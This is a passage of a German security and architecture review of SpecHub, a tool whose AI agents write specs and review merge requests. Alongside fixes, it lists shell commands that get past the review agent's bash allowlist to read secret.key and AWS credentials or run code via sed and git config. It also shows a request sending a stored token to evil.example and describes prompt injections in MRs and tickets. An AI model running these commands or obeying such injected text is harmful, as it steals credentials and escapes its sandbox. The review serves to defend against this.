# SpecHub – Code- & Architektur-Review

**Stand:** 11.12.2026 · **Basis:** Branch `main` (HEAD `91262bc`) **plus** die gesamte nicht committete Arbeitskopie (36 geänderte, 9 gelöschte, 40 neue Dateien)
**Umfang:** gesamter Quellcode unter `src/` (ohne `src/generated`), `prisma/`, `skills/`, `scripts/`, Docker-Setup
**Methodik:** vollständiges Lesen aller Dateien in vier Bereichen (Agent-Layer, Integrationen, API/Services, Frontend), dazu `tsc --noEmit`, `eslint` und `prisma migrate diff`. Die kritischen Befunde wurden einzeln gegengeprüft, die Bash-Policy des Reviews auch mit echten Kommandos.

> Hinweis: Während des Reviews hat sich `src/lib/specs/service.ts` geändert (neu: `adoptExisting`/`createAdoptedChange`). Zeilenangaben können daher um ein paar Zeilen abweichen.

---

## 1. Zusammenfassung

SpecHub ist für einen PoC **erstaunlich sauber gebaut**:
- klare Schichten: dünne Route-Handler → Services → Integrations-Clients
- eine Abstraktion für die LLM-Engines und eine für GitHub/GitLab
- konsequent verschlüsselte Secrets
- ein durchdachter Umgang mit nicht vertrauenswürdigen Repositories (keine Repo-Hooks, kein `.claude`-Settings-Loading, Prompt-Hygiene)

TypeScript und ESLint laufen fehlerfrei, und die Migrationen passen zum Schema.

Die Probleme liegen **nicht in der Grundstruktur**. Sie liegen in vier Bereichen:

1. **Sicherheit der Agent-Ausführung:** Die Bash-Policy der Code-Reviews ist umgehbar. Damit ist Codeausführung aus einem fremden MR heraus möglich, inklusive Zugriff auf Tokens und den Schlüssel.
2. **Fehlender Schutz der HTTP-API:** keine Authentifizierung, kein CSRF-/Origin-Schutz, und gespeicherte Tokens lassen sich an beliebige URLs senden. Jede Webseite, die man im Browser öffnet, kann die lokale Instanz fernsteuern.
3. **Nebenläufigkeit und Zustand:** ungeschützte Statusübergänge, doppelte Veröffentlichungen und viel prozessinterner Zustand ohne Begrenzung.
4. **Wartbarkeit:** keine Tests, sehr große Client-Komponenten, Reste der entfernten Implementierungsstufe und rund 10.000 Zeilen nicht committeter Code.

**Gesamteindruck:** Die Architektur ist solide und erweiterbar (Note ca. **B**). Die Sicherheitslage ist für ein Tool, das fremden Code von Agenten lesen lässt und Schreib-Tokens für SCM und Jira hält, aber **nicht ausreichend (D)**. Die Punkte aus Abschnitt 4 sollten vor jeder Ausweitung des Nutzerkreises behoben werden.

| Bereich | Bewertung | Kurzbegründung |
|---|---|---|
| Architektur / Schichtung | 🟢 gut | dünne Routen, Services, Provider- und Engine-Interfaces, AsyncLocalStorage für den Workspace |
| Integrationen (GitHub/GitLab/Jira) | 🟢/🟡 | robuste Schreibpfade (fast-forward, atomare Refs); einige Abstraktionslecks, fehlende Timeouts |
| Agent-Layer | 🟡 | gute Tool/Engine-Trennung; Review-Sandbox und Symlinks unsicher |
| Sicherheit | 🔴 | CSRF/SSRF, Bash-Policy umgehbar, Env per Denylist |
| Nebenläufigkeit / Datenintegrität | 🟡/🔴 | Check-then-act-Races, keine Transaktionen, GET mit Seiteneffekten |
| Frontend | 🟡 | konsistente SWR-Nutzung, sicheres Markdown; Riesen-Komponenten, viel Polling |
| Tests / Qualitätssicherung | 🔴 | keine Tests, keine CI |
| Repo-Hygiene | 🔴 | 4 Commits, rund 10k Zeilen uncommitted, toter Code |

---

## 2. Architektur-Überblick

```
Browser (React 19, SWR, EventSource)
   │  fetch /api/** (+ ?workspace=)          SSE /spec/events, /reviews/:id/events
   ▼
Route-Handler (src/app/api/**, ~50 Stück, meist 1–10 Zeilen)
   │  json()-Wrapper: Fehler → JSON/Status, Workspace → AsyncLocalStorage
   ▼
Services
   ├─ specs/service.ts      Spec-Lebenszyklus (generate/refine/publish/undo/import)
   ├─ review/service.ts     MR-Inbox, Reviews, Publish, Merge/Approve, lokale Branches
   ├─ overview/service.ts   Pipeline-Board (Jira × Changes × MRs × lokale Clones)
   └─ projects.ts, settings.ts, workspaces.ts
   ▼
Integrationen                         Agent-Ausführung
   ├─ scm/ (Provider-Interface)          ├─ agent/engines/{pi, claude-agent-sdk}
   │    ├─ github.ts (Octokit)           ├─ agent/tools (ToolDef: zod + execute)
   │    └─ gitlab.ts (REST v4)           ├─ agent/runtime.ts (Spec-Runs)
   ├─ jira/ (client, sync, wiki)         ├─ review/runtime.ts (Review-Runs, Claude SDK direkt)
   ├─ local/ (Host-Clones via git)       ├─ openspec/cli.ts (Validierung in Sandbox)
   └─ openspec CLI                       └─ agent/events.ts (RunRegistry, in-memory)
   ▼
SQLite (Prisma 7 + better-sqlite3)   /data: secret.key, repos/, workspaces/, sandboxes/
```

### Stärken

- **Dünne Routen, klare Services:** Die Route-Handler lesen nur Parameter und rufen einen Service auf. Fehler werden zentral im `json()`-Wrapper (`src/lib/api/handler.ts`) übersetzt, über `AppError`/`ConfigError`/`RateLimitError` mit Codes.
- **Workspace-Kontext über `AsyncLocalStorage`** (`src/lib/workspace-context.ts`): Settings werden pro Workspace aufgelöst, auch in Agent-Runs, die im Hintergrund weiterlaufen. Das ist elegant gelöst.
- **Engine-neutrale Tools:** `ToolDef` beschreibt ein Tool als zod-Shape plus `execute`. Dazu kommen zwei Adapter (pi, Claude Agent SDK) hinter `AgentEngine`/`AgentSession`. Spec-Agenten bekommen keine Built-in-Tools, sondern nur SpecHub-Tools. Alle Schreibzugriffe gehen über `normalizeArtifactPath` in die DB.
- **Vorsichtige Schreibpfade gegenüber SCM:**
  - GitHub nutzt `updateRef(force:false)`.
  - Lokale Pushes laufen nur per Fast-Forward, mit expliziter `sha:refs/heads/x`-Refspec und ohne Hooks.
  - git wird überall per `execFile` ohne Shell aufgerufen, Branch-Namen laufen durch `safeBranch`. Klassische Command-Injection gibt es nicht.
- **Umgang mit nicht vertrauenswürdigem Repo-Inhalt:**
  - `core.hooksPath=/dev/null`
  - `settingSources: []`
  - im Review-Workspace werden Symlinks entschärft
  - Ticket- und MR-Inhalte werden im Prompt als Daten markiert
- **Secrets:** AES-256-GCM im Ruhezustand, nie im `GET /api/settings`. Die Fehler-Ausgabe von git wird mit `redact()` bereinigt.
- **Rate-Limits:** `RateLimitError.retryAt` wird aus den Provider-Headern berechnet, die Inbox nutzt Single-Flight und Backoff.
- **Frontend:**
  - Typen werden per `import type` vom Server übernommen.
  - Der Navigationszustand steht in der URL.
  - Detail-Views werden per `key` neu gemountet, so bleibt kein veralteter Zustand hängen.
  - Markdown ist ohne `rehype-raw` gerendert, Diffs als Text-Nodes. Kein XSS gefunden.
- **Migrationen:** Alle sind additiv, `prisma migrate diff` zeigt keine Abweichung, der Backfill `mr_handback_backfill` ist deterministisch.
- **`scripts/mock-services.mjs`** ist ein brauchbares Offline-Harness für Jira, GitHub, GitLab und LLM und eignet sich als Basis für Integrationstests.

---

## 3. Priorisierte Befundliste (Überblick)

| # | Schwere | Befund | Ort |
|---|---|---|---|
| S1 | 🔴 kritisch | Review-Bash-Policy umgehbar → Codeausführung, Zugriff auf `secret.key`, DB und `~/.aws` | `src/lib/review/policy.ts` |
| S2 | 🔴 kritisch | Gespeicherte Tokens werden an eine frei gewählte URL gesendet (SSRF/Token-Exfiltration) | `src/lib/scm/request.ts:17`, `src/lib/settings.ts:366,429,439`, `api/settings/test-jira`, `api/jira/boards` |
| S3 | 🔴 hoch | Keine Auth, kein CSRF-/Origin-/Host-Schutz, `readJson` ignoriert den Content-Type | `src/lib/api/handler.ts:41`, kein `proxy.ts` |
| S4 | 🟠 hoch | Agent-Env per Denylist gefiltert (AWS-Keys fehlen) | `src/lib/review/runtime.ts:173`, `src/lib/impl/checks.ts:52` |
| S5 | 🟠 hoch | Spec-Tools folgen Symlinks aus Repo-Snapshots | `src/lib/repo/workspace.ts:40`, `src/lib/scm/index.ts:91`, `openspec/cli.ts:88` |
| S6 | 🟠 hoch | Fork-PR: Checkout/Push trifft den gleichnamigen Branch im Ziel-Repo | `src/lib/review/service.ts:655`, `src/lib/local/repos.ts:303` |
| S7 | 🟠 hoch | Merge-Button im Overview ohne `headSha` → ungeprüfte Commits werden gemerged | `src/components/overview/pipeline-board.tsx:326` |
| C1 | 🟠 hoch | Review-Start und Publish nicht idempotent → doppelte Kommentare im MR | `src/lib/review/service.ts:422`, `src/lib/review/publish.ts:95` |
| C2 | 🟡 mittel | SpecChange-Statusmaschine ohne Guard, Race zwischen `startRun` und `recoverStale` | `src/lib/specs/service.ts:82,248,291` |
| C3 | 🟡 mittel | GET-Endpunkte mit Seiteneffekten (Jira-Transitions, Deletes) | `src/lib/overview/service.ts:531,539` |
| C4 | 🟡 mittel | GitLab `commitToBranch`: Check-then-act überschreibt fremde Pushes | `src/lib/scm/gitlab.ts:294` |
| C5 | 🟡 mittel | Keine Sperre pro lokalem Clone; Polling erzeugt `index.lock` | `src/lib/local/repos.ts` |
| C6 | 🟡 mittel | SpecHub schreibt `refs/remotes/origin/*` in beliebig gematchte Clones | `src/lib/local/repos.ts:110,276` |
| R1 | 🟡 mittel | Keine Timeouts und kein Budget für Spec- und Review-Sessions, Octokit ohne Timeout | `engines/*`, `scm/github.ts:53` |
| R2 | 🟡 mittel | Snapshot-Pruning löscht Snapshots, die gerade benutzt werden; die Validierungs-Sandbox ist geteilt | `scm/index.ts:107`, `openspec/cli.ts:82` |
| R3 | 🟡 mittel | RunRegistry und rund 10 globale Caches wachsen unbegrenzt | `agent/events.ts:42`, diverse |
| R4 | 🟡 mittel | Regex vom LLM läuft im Main-Thread (ReDoS friert den Server ein) | `src/lib/repo/workspace.ts:137` |
| Q1 | 🟡 mittel | Keine Eingabevalidierung an der API-Grenze (zod nur für Tools) | `readJson`, `projects.ts:120` |
| Q2 | 🟡 mittel | Reviews und Handbacks sind nicht workspace-gebunden | `schema.prisma` (`CodeReview`, `MrHandback`) |
| Q3 | 🟡 mittel | Keine Tests, keine CI | – |
| Q4 | 🟡 mittel | Große Client-Komponenten (700–890 Zeilen) | `ticket-details.tsx`, `mr-details.tsx`, `settings-form.tsx` |
| Q5 | 🟡 mittel | Toter Code und Spalten aus der entfernten Implementierungsstufe | `src/lib/impl/**`, `schema.prisma` |
| Q6 | 🟡 mittel | Repo-Hygiene: rund 10k Zeilen uncommitted | Git |

Details folgen in den nächsten Abschnitten.

---

## 4. Sicherheit

### S1 🔴 Review-Bash-Policy ist umgehbar (Codeausführung aus fremden MRs)

`src/lib/review/policy.ts` soll als Shell-Text-Allowlist verhindern, dass der Review-Agent Code aus dem MR ausführt oder den Workspace verlässt. Folgende Kommandos gibt `checkReviewCommand` frei (geprüft mit einer Kopie der Funktion, Ergebnis `null` = erlaubt):

| Kommando | Wirkung |
|---|---|
| `cd .. && cd .. && cd .. && cd .. && cat ./secret.ke?` *(nach einem vorherigen `cd src`)* | Relative Pfade werden gegen das **Start-cwd** aufgelöst, nicht gegen das cwd nach jedem `cd`. Jedes `..` landet so scheinbar „innerhalb“ des Workspace. Die Glob-Zeichen umgehen die Regex `secret\.key`. |
| `cd ..` ×5 `&& cat home/node/.aws/credentials` | Pfade ohne `..` und ohne `/` am Anfang werden gar nicht geprüft. |
| `sed -n '1e id' README.md` | GNU-sed `e` führt beliebige Shell-Kommandos aus (das Image ist Debian). |
| `GIT_EXTERNAL_DIFF=./x.sh git diff …` | `VAR=`-Präfixe werden vor der Prüfung entfernt (Zeile 48). Damit läuft ein Skript aus dem MR. |
| `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0=./x.sh git status` | umgeht das Verbot von `-c` |
| `sort -o .git/config evil.txt`, `uniq evil.txt .git/config` | `.git` ist beschreibbar. Damit lässt sich `core.fsmonitor` setzen, und beim nächsten `git`-Aufruf läuft Code. |

**Folgen:**
- Das Code-Review ist ausdrücklich für **fremde** MRs gedacht. Eine Prompt-Injection im MR-Text oder in einem Code-Kommentar reicht für Codeausführung als User `node`.
- Die OS-Sandbox ist standardmäßig aus (`implSandbox = false`), das Netzwerk ist also offen.
- Erreichbar sind dann:
  - `/data/secret.key` plus `spechub.db`: Damit lassen sich alle Tokens entschlüsseln.
  - `~/.aws` (gemountet)
  - das beschreibbare `/app`
  - `~/dev` des Hosts, read-write gemountet. Über git-Hooks in den eigenen Clones wird daraus Codeausführung auf dem Host.
- Auch ohne Netzwerk ist Exfiltration möglich: über `add_review_comment` plus `autoPublish`.

**Empfehlung:** Eine Denylist über Shell-Text lässt sich nicht dicht machen. Zwei Wege:

1. **Bash im Review ganz entfernen.** Stattdessen feste MCP-Tools mit `execFile` und festen Argumenten (`git_log`, `git_show`, `git_blame`, `git_diff`). `get_diff`, Read, Grep und Glob decken fast alles ab.
2. **Die OS-Sandbox (bubblewrap) für Reviews verpflichtend machen.** Ist sie nicht verfügbar, bricht das Review ab (fail closed). Der Review-Workspace und `/tmp` werden read-only gebunden, ohne Netz, ohne `/data` und ohne Host-Mounts.

Zusätzlich sollte `secret.key` außerhalb des Volumes liegen, das der Agent sehen kann, etwa per Env-Variable oder Docker-Secret.

### S2 🔴 Gespeicherte Tokens an beliebige URL (SSRF / Token-Diebstahl)

`scmFromBody` (`src/lib/scm/request.ts:17`), `test-jira` und `jira/boards` übernehmen eine **nicht gespeicherte** URL aus dem Request-Body. Bei leerem Token greifen sie auf das **gespeicherte** Token zurück (`settings.ts`: `overrides?.token || decrypt(...)`).

```
POST /api/settings/test-scm   {"provider":"gitlab","url":"https://evil.example"}
→ der Server schickt PRIVATE-TOKEN <gespeichertes GitLab-Token> an evil.example
```

Dasselbe gilt für GitHub (Bearer), Jira (Basic, PAT oder Crowd-Cookie), `/api/scm/repos` und `/api/scm/branches`. Zusammen mit S3 kann das **jede Webseite** auslösen, die der Nutzer gerade offen hat.

**Empfehlung:** Ein Override der URL nur zulassen, wenn auch ein Token mitgeschickt wird. Anders gesagt: Das gespeicherte Token wird nur zusammen mit der gespeicherten URL verwendet. Dasselbe gilt sinngemäß für `PUT /api/settings`: Ändert sich `llmBaseUrl`, `claudeBaseUrl`, `githubApiUrl` oder `gitlabBaseUrl`, muss das zugehörige Secret neu eingegeben oder ausdrücklich bestätigt werden.

### S3 🔴 Keine Authentifizierung, kein CSRF-/Origin-Schutz

- Es gibt weder `proxy.ts` (die Middleware in Next 16) noch eine Origin-Prüfung.
- `readJson` (`handler.ts:41`) parst jeden Body unabhängig vom `Content-Type`. Ein `fetch(..., {mode:"no-cors", body: "..."})` mit `text/plain` ist ein *simple request* **ohne Preflight**.
- Damit kann jede Webseite POSTs an `http://127.0.0.1:3000` schicken:
  - Generate, Implement, Push, Publish, Review starten
  - `merge-requests/action` mit `action:"merge"` (`headSha` ist optional)
  - S2 ausnutzen
- Ohne Prüfung des `Host`-Headers kann DNS-Rebinding zusätzlich die **Antworten** lesen.
- `docker-compose.yml` bindet zu Recht nur an `127.0.0.1`. Das schützt aber **nicht** vor dem Browser des Nutzers selbst.

**Empfehlung (ca. 30 Zeilen `src/proxy.ts`):**
- `Host` muss `127.0.0.1:3000` oder `localhost:3000` sein (konfigurierbar).
- Bei nicht-GET-Requests muss `Origin` gleich dem eigenen Host sein, oder `Sec-Fetch-Site: same-origin`.
- `Content-Type: application/json` für JSON-Bodies erzwingen.
- Optional ein Installations-Token als Cookie mit `SameSite=Strict`, sobald die App nicht mehr nur lokal läuft.

### S4 🟠 Agent-Umgebung per Denylist gefiltert

`review/runtime.ts:173` entfernt nur die in `SECRET_ENV_VARS` (`impl/checks.ts:52`) aufgeführten Variablen. Es fehlen u. a. `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY` und `AWS_SESSION_TOKEN`. Ohne bubblewrap wird `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB=0` gesetzt. Der Kommentar dazu („the policy hook blocks env/printenv, /proc and $VAR access“) stimmt wegen S1 nicht.

Außerdem schreibt der pi-Adapter Bedrock-Credentials in das **globale** `process.env` (`agent/engines/pi/model.ts:33`). Dadurch landen sie in jedem Kindprozess, z. B. `openspec/cli.ts:48` und `impl/git.ts:13`.

**Empfehlung:** Die Umgebung per Allowlist aufbauen (PATH, HOME, LANG, TERM, die eine benötigte Credential) und Credentials pro Aufruf übergeben statt über `process.env`.

### S5 🟠 Symlinks in Spec-Snapshots

- Repo-Snapshots werden per tar entpackt, Symlinks bleiben dabei erhalten (`scm/index.ts:91`).
- `RepoWorkspace.resolve()` (`repo/workspace.ts:40`) prüft nur lexikalisch. `fs.readFile` und `fs.stat` folgen dem Link trotzdem.
- Dasselbe gilt für `read_specs` (`agent/tools/index.ts`) und `materializeSandbox` (`openspec/cli.ts:88`).

Szenario: Ein Repo enthält `docs/x -> /data/secret.key`. Eine Ticket-Injection bittet den Agenten, die Datei zu lesen. Der Inhalt landet im LLM-Kontext und im Spec-Artefakt, und das wird später ins Repo gepusht.

**Empfehlung:** In `ensureRepoSnapshot` das schon vorhandene `neutralizeSymlinks` aufrufen, oder in `resolve()` per `realpath`/`lstat` prüfen.

### S6 🟠 Fork-PRs: Checkout und Push gegen das falsche Repo

`mrBranch` (`review/service.ts:655`) nimmt `mr.sourceBranch` und arbeitet damit immer gegen `m.repository`, also das **Ziel**-Repo. `MergeRequestDetail` kennt das Quell-Repo gar nicht (GitHub `head.repo.full_name`, GitLab `source_project_id`).

Szenario: Ein Fork-PR `contrib:main → org:main`.
- „Check out“ wechselt im Clone auf `org/main`. Der Reviewer sieht dann den falschen Code.
- „Push“ pusht lokale `main`-Commits direkt auf `org/main`, sofern der Branch nicht geschützt ist.

**Empfehlung:** `sourceRepository` ins Detail-Objekt aufnehmen und lokale Aktionen für Fork-PRs sperren, oder sie read-only über `refs/pull/N/head` bzw. `refs/merge-requests/N/head` abwickeln.

### S7 🟠 Merge ohne Head-Prüfung im Overview

`ReviewRequestCard.merge()` (`pipeline-board.tsx:326`) schickt kein `headSha`. Der Server prüft den Head aber nur, wenn einer mitkommt (`review/service.ts:632`). Die Daten im Overview sind bis zu 60 Sekunden alt. Hat der Autor nach dem Approve noch gepusht, werden diese ungeprüften Commits mit gemerged.

**Empfehlung:** Server-seitig `headSha` für `merge` und `approve` **verpflichtend** machen, und im Overview den approbierten Head mitschicken.

### Weitere Sicherheits-Punkte (niedriger)

- **Token in der git-Kommandozeile:** `-c http.extraHeader=Authorization: Basic …` (`local/repos.ts:281,359`) ist per `ps` bzw. `docker top` sichtbar. Besser über `GIT_CONFIG_COUNT`/`GIT_CONFIG_KEY_n` in der Umgebung übergeben (wird für `safe.directory` schon so gemacht).
- **GitLab-Pagination** folgt absoluten `Link`-URLs und schickt dabei das Token mit (`gitlab.ts:55,126`). Es sollte geprüft werden, dass die Origin gleich bleibt.
- **Bilder in Markdown** (`components/markdown.tsx:18`): LLM-Ausgaben und MR- oder Jira-Texte können `![](https://evil/?q=…)` enthalten. Das Bild lädt automatisch und wird so zum Exfiltrations- oder Tracking-Kanal. Besser `disallowedElements={["img"]}` setzen oder Bilder als Links rendern.
- **`get_jira_issue`** akzeptiert jeden Key (`agent/tools/index.ts:124`). Eine Injection kann damit vertrauliche Tickets in Specs ziehen. Besser auf verlinkte oder Parent-Issues beschränken.
- **Kopierbare Shell-Befehle** setzen Pfad und Branch in doppelte Anführungszeichen (`implement-panel.tsx:47`, `local-branch.tsx:59`). Besser single-quoten und escapen.
- **`secret.key` liegt im selben Volume wie die DB.** Die Verschlüsselung schützt also nur gegen ein Leck der DB-Datei allein. Für einen PoC ist das okay, es sollte aber dokumentiert sein.

---

## 5. Nebenläufigkeit & Datenintegrität

### C1 🟠 Doppelte Reviews und doppelte Veröffentlichung

- **`startReview`** (`review/service.ts:422`): Zwischen der Prüfung „läuft schon?“ und `codeReview.create` liegt ein Netzwerk-Call. Der Registry-Key ist die Review-ID, nicht der MR. Zwei Klicks erzeugen daher zwei RUNNING-Reviews, mit `autoPublish` veröffentlichen beide. Außerdem vergleicht der Check den rohen `repository`-Input, gespeichert ist aber `mr.repository`. Anders geschriebene Groß-/Kleinschreibung umgeht den Check.
- **`publishReview`** (`review/publish.ts:95`): liest die DRAFT-Kommentare, postet sie und markiert sie erst danach. Bei einem Doppelklick oder zwei Tabs wird jeder Befund doppelt gepostet. Die Summary wird bei jedem Publish erneut gepostet, `summaryPublishedAt` wird dabei nicht geprüft.

**Empfehlung:**
- Kommentare atomar beanspruchen: `updateMany({ where: { id, status: "DRAFT" }, data: { status: "PUBLISHING" } })`, und nur weitermachen, wenn genau eine Zeile betroffen war.
- Ein Lock pro MR in der Registry.
- Die Summary überspringen, wenn sie schon veröffentlicht ist.

### C2 🟡 SpecChange-Statusmaschine ohne Guard

- Status sind freie Strings (`GENERATING|DRAFT|PUBLISHED|ERROR`, dazu `AgentRun.status`). Die Übergänge sind über Service, Runtime und `recoverStale` verstreut. Kein Update ist ein Compare-and-Set.
- **Verwaiste Runs:** `startRun` (`specs/service.ts:248`) schreibt die `AgentRun`-Zeile **vor** `runRegistry.start()`. Zwei parallele Requests bestehen beide `isActive`. Der zweite wirft dann einen einfachen `Error`: Ergebnis ist ein 500 und eine verwaiste Zeile im Status RUNNING.
- **Falsches „server restarted“:** `startGeneration` legt die Change mit `GENERATING` an und registriert den Run erst nach einem weiteren `await`. Ein paralleles `GET /spec` ruft `recoverStale` auf und markiert den ganz neuen Run als „server restarted“.
- **Publish:** `publishChange` ist nicht als Run registriert. Ein Refine kann deshalb parallel zum Branch-Anlegen starten.

**Empfehlung:**
- Den Registry-Slot **synchron vor dem ersten `await`** reservieren.
- Übergänge als `updateMany({ where: { id, status: expected } })` schreiben.
- Eine kleine `transition(change, from, to)`-Funktion als einzigen Schreibpfad einführen.
- Publish als Run behandeln.
- Prisma-Enums nutzen (werden für SQLite unterstützt).

### C3 🟡 GET mit Seiteneffekten

- `buildOverview` bzw. `buildTicketStage` (`overview/service.ts:531,539`) löscht veraltete Overrides und **verschiebt Jira-Tickets** (`syncJiraStatus`), und das bei jedem Poll.
- `findChange` schreibt über `recoverStale` bei jedem GET, auch auf der SSE-Route.
- Zusammen mit S3 reicht ein `<img src="http://127.0.0.1:3000/api/overview">` auf einer fremden Seite, um Jira-Transitions auszulösen.

**Empfehlung:** Den Jira-Sync in die Schreibpfade verlagern (nach Publish, MR-Erstellung oder Merge) oder in einen Timer. GET-Routen bleiben dann rein lesend.

### C4 🟡 GitLab `commitToBranch` überschreibt fremde Pushes

`gitlab.ts:294` prüft den Head und macht danach einen separaten `POST /commits`. GitLab kennt dabei kein Compare-and-Swap. Pusht ein Kollege dazwischen, revertieren die Voll-Inhalt-Updates von SpecHub dessen Änderungen, und es kommt kein `BRANCH_MOVED`.

**Empfehlung:** `last_commit_id` pro Action setzen. GitLab lehnt dann ab, wenn sich die Datei geändert hat.

### C5 / C6 🟡 Lokale Clones

- **Keine Sperre pro Clone (C5):** `readCheckout` (gepollt), `checkoutFeatureBranch`, `fetchBranches` und `checkConflicts` laufen parallel. `git status` ohne `--no-optional-locks` schreibt `index.lock`. Ein `git commit` des Nutzers schlägt dann sporadisch mit „index.lock exists“ fehl. Abhilfe: `GIT_OPTIONAL_LOCKS=0` setzen und mutierende Operationen per Mutex pro `realpath(dir)` serialisieren.
- **Falsche Clones und falsche Refs (C6):** `findLocalRepo` matcht auf **irgendeinen** Remote und ignoriert den Host. `fetchBranches` schreibt und löscht dann `refs/remotes/origin/*`. Bei einem Clone mit `origin` = eigener Fork und `upstream` = org/repo überschreibt SpecHub die Tracking-Refs des Forks. Abhilfe: auch auf den Host matchen und in den Namespace des tatsächlich gematchten Remotes fetchen (oder in `refs/spechub/*`). Tracking-Refs nicht löschen.
- **Porcelain-Parsing:** `status --porcelain` wird per `slice(3)` geparst. Renames und Pfade in Anführungszeichen werden dabei falsch gelesen. Besser `--porcelain -z` verwenden.
- **GitLab-URL:** `remoteAuth` entfernt das Suffix `/api/v4` nicht (`local/repos.ts:262`), anders als der API-Client. Besser wäre eine Provider-Methode `cloneUrl(fullName)`.

### Transaktionen

`importExisting`, `createAdoptedChange`, `undoLastRun`, die Abschluss-Updates von `publishChange` und `deleteProject` bestehen aus mehreren einzelnen Writes **ohne** `db.$transaction`. Scheitert einer davon in der Mitte, bleiben halbe Zustände zurück, z. B. eine PUBLISHED-Change ohne Artefakte. Der Import lehnt dann mit „already has specs“ ab.

Außerdem bricht `deleteProject` laufende Runs nicht ab und räumt Sandboxes und Workspaces auf der Platte nicht auf.

Prisma-Fehler wie P2002 (unique) oder P2025 (nicht gefunden) kommen als 500 mit roher Prisma-Meldung beim Client an. Sie sollten im `json()`-Wrapper auf 409 bzw. 404 abgebildet werden.

---

## 6. Ressourcen, Robustheit, Performance

### R1 Timeouts & Budgets
- Spec- und Review-Sessions haben nur `maxTurns`: keinen Wall-Clock-Timeout und kein `maxBudgetUsd` (`engines/claude-agent-sdk/index.ts:258`, `engines/pi/index.ts:99`). Ein hängender Stream blockiert das Ticket bzw. den MR bis zum nächsten Neustart.
- Ein nicht-numerisches `SPECHUB_AGENT_MAX_TURNS` ergibt `NaN` und schaltet damit das Turn-Limit von pi ab.
- **Octokit** hat keinen Request-Timeout (`scm/github.ts:53`). Hängt ein Tarball-Download, bleibt das Promise in `snapshotLocks`, und alle späteren Runs für diesen SHA warten ewig.
- tar- und git-Aufrufe haben ebenfalls keine Timeouts. Tarballs werden komplett im Speicher gepuffert.
- **Cancel während der Vorbereitung** (Snapshot, Sandbox) wird ignoriert: Der Abort-Listener hängt erst nach dem Anlegen der Session, ein bereits abgebrochenes Signal feuert nicht (`agent/runtime.ts:185`, `review/runtime.ts`). Abhilfe: zwischen den Phasen `signal.throwIfAborted()` aufrufen und das Signal an die Downloads durchreichen.

### R2 Gemeinsam genutzte Verzeichnisse
- **Snapshot-Pruning:** Es bleiben nur die neuesten 3 SHAs pro Repo (`scm/index.ts:107`), ohne Referenzzählung. Laufende Refine-Runs auf einem älteren `baseCommitSha` verlieren dadurch ihren Snapshot.
- **Validierungs-Sandbox:** fester Pfad, wird per `rm -rf` neu aufgebaut (`openspec/cli.ts:82`). Validierung aus der UI und `validate_specs` des Agenten kommen sich in die Quere, es entstehen Phantom-Fehler. Abhilfe: `mkdtemp` pro Validierung.
- Temp-Tarballs heißen `${pid}-${Date.now()}` und können kollidieren. Abhilfe: `mkdtemp`.
- Review-Verzeichnisse und Sandboxes überleben Neustarts. `healStale` korrigiert nur die DB. Aktuell belegen `data/repos` 405 MB und `data/workspaces` 313 MB, ohne Aufräum-Job.

### R3 In-Memory-Zustand
- Die `RunRegistry` (`agent/events.ts:42`) wird nie geleert. Für jede Change und jedes Review bleiben bis zu 2000 Events im Speicher, inklusive großer Tool-Ausgaben. `subscribe()` legt sogar für unbekannte Keys Einträge an.
- Es gibt **rund 10 eigene `globalThis`-Caches**, jeder mit eigener TTL-Logik und ohne Größenlimit: `__spechubMrDetails`, `__spechubInboxCache`, `__spechubPrLive`, `__spechubTitles`, `__spechubBoards`, `__spechubLocalScan`, `__spechubLocalFetch`, `__spechubRemoteTasks`, `__spechubMe`, `__spechubAuthorStatus`, `__spechubJiraSync`.
- **Empfehlung:** ein kleines gemeinsames `ttlCache<K,V>({ ttl, max })` mit LRU-Begrenzung und Workspace-Präfix im Key. Fertige Runs nach N Minuten aus der Registry entfernen.
- Grundsätzlich ist das Design „ein langlebiger Node-Prozess“. Horizontale Skalierung, mehrere Container oder Serverless sind damit ausgeschlossen. Für den PoC ist das okay, es sollte aber in der README als Architekturentscheidung stehen.

### R4 ReDoS
`search` in `repo/workspace.ts:137` führt `new RegExp(query)` mit einer Regex vom LLM über alle Dateien aus, und zwar im Main-Thread. Ein katastrophales Muster friert den **ganzen Server** ein, inklusive UI und anderer Runs. Abhilfe: ripgrep per `execFile` mit Timeout, oder re2.

### Performance des Overviews
- `buildTicketStage` (`overview/service.ts:609`) baut das **komplette** Workspace-Overview, also alle Boards, Changes, Inbox und Live-PRs, nur um die Stage **eines** Tickets zu bestimmen.
- `overviewTasks` startet bei jedem Poll ein `git rev-parse` pro veröffentlichter Change und Repo, ohne Cache.
- `listChangesForOverview` lädt alle Changes, die es je gab. Gemergte PRs werden alle 10 Minuten mit unbegrenzter `Promise.all`-Parallelität neu geladen.
- `listChangeSummaries` (`specs/service.ts:192`) ist ein sequenzielles N+1 (`artifactRepoKeys` pro Change). Ein `groupBy` reicht.

### Lange Arbeit im Request
`publishReview` wartet mindestens 1 Sekunde pro Kommentar (`PUBLISH_GAP_MS`), bei 30 Kommentaren also über 30 Sekunden in einem POST. Auch `publishChange`, `validateChange` und `createMergeRequests` arbeiten Repos sequenziell im Request ab. Bricht der Client ab, bleibt die Arbeit halb erledigt. Besser als Hintergrund-Job über die vorhandene `runRegistry` abbilden. Dann bekommt Publish auch Fortschritt per SSE.

---

## 7. Code-Qualität & Wartbarkeit

### Q1 Validierung an der API-Grenze
zod ist eine Dependency, wird aber nur für Agent-Tools genutzt.
- `readJson<T>` ist ein ungeprüfter Cast. Kaputtes JSON wird stillschweigend zu `{}`.
- `updateSettings` (`settings.ts`) bildet rund 40 Felder einzeln von Hand ab, dazu zwanzig Zeilen `if (input.x === null) data.x = null`.
- `projects.ts:120`: Ist `input.name` kein String, gibt es einen `TypeError` und damit einen 500er.
- `moveTicket` vertraut einem `baseStage`, das der Client mitschickt.

**Empfehlung:**
- Pro Route ein zod-Schema, z. B. `json(schema, async (body, ctx) => …)`.
- Das Settings-Schema daraus generieren: Felder, Defaults, Secret-Flag und Env-Fallback **einmal** deklarieren und daraus `PublicSettings`, `SettingsInput`, das Update-Mapping und die Getter ableiten. Das spart mehrere hundert Zeilen und beseitigt Inkonsistenzen. Ein Beispiel: `getClaudeAgentConfig` nutzt `llmThinkingLevel` der Spec-Engine.
- Ungültiges JSON mit 400 ablehnen.

### Q2 Datenmodell
